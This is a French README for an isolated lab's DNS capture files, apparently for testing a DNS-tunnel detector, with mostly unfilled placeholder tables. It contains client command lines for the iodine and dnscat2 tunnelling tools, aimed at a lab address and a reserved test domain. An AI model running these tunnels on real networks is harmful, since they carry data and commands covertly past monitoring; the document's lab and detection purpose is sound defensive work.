# Captures du laboratoire

Trafic DNS réel, enregistré dans deux machines virtuelles isolées.

> **À compléter** : les cases « à remplir » attendent les valeurs relevées pendant
> l'enregistrement. Ne rien inscrire qui n'ait été mesuré.

## Environnement

| Élément | Valeur |
|---|---|
| Virtualisation | VMware Workstation, segment LAN isolé `dnslab` |
| Victime | Ubuntu 24.04, 192.168.56.10 (client du tunnel et enregistrement) |
| Attaquant | Kali Linux, 192.168.56.20 (serveur du tunnel) |
| Domaine du tunnel | `tunnel.test` (`.test` est réservé aux essais) |
| Isolation vérifiée (`ping 8.8.8.8` échoue sur les deux VM) | à remplir : date et heure |
| Version d'iodine, victime / attaquant (`iodine -v`) | à remplir |
| Commit du client dnscat2 (`git -C ~/dnscat2 rev-parse --short HEAD`) | à remplir |

Le trafic normal est enregistré avant l'isolation, avec un accès Internet et sans aucun outil de
tunnel actif. Dans ces deux fichiers, l'adresse de la victime est donc différente.

## Usage des fichiers

- `normal_1.pcap` : vérification des seuils sur une navigation réelle (phase 7).
- `normal_2.pcap`, `iodine.pcap`, `dnscat2.pcap` : **test final uniquement**. Résultats non consultés
  avant la phase 12.
- Le modèle est entraîné sur des captures publiques (GraphTunnel), qui ne sont pas dans ce dépôt.

## Trafic normal

| Fichier | Date | Début (UTC) | Durée | Adresse de la victime | Activités |
|---|---|---|---|---|---|
| `normal_1.pcap` | à remplir | à remplir | à remplir | à remplir | à remplir |
| `normal_2.pcap` | à remplir | à remplir | à remplir | à remplir | à remplir |

## Tunnels

Toutes les heures sont en UTC (`date -u +%FT%TZ`). Le **début de l'attaque** est l'heure de
lancement du client : il sert à mesurer le délai de détection.

| Fichier | Outil et options du client | Début de l'attaque | Fin | Données envoyées |
|---|---|---|---|---|
| `iodine.pcap` | `iodine -f -r -P ... 192.168.56.20 tunnel.test` | à remplir | à remplir | à remplir (prévu : `dummy.bin`, 1 000 000 octets) |
| `dnscat2.pcap` | `dnscat --dns server=192.168.56.20,port=53,domain=tunnel.test` | à remplir | à remplir | à remplir (prévu : `small.bin`, 20 000 octets, et des commandes) |

## Intégrité

| Fichier | Nombre de paquets | SHA-256 |
|---|---|---|
| `normal_1.pcap` | à remplir | à remplir |
| `normal_2.pcap` | à remplir | à remplir |
| `iodine.pcap` | à remplir | à remplir |
| `dnscat2.pcap` | à remplir | à remplir |

Nombre de paquets : `capinfos -c FICHIER`. Empreinte : `sha256sum FICHIER`, ou
`Get-FileHash FICHIER` sous Windows.

## Données personnelles

Les fichiers envoyés dans les tunnels ne contiennent que des octets aléatoires. Aucun compte
personnel n'a été utilisé. Liste des noms de domaine relue avant publication :

- [ ] `normal_1.pcap`
- [ ] `normal_2.pcap`

## Remarques

À remplir : incidents, enregistrements recommencés, écarts par rapport au guide.
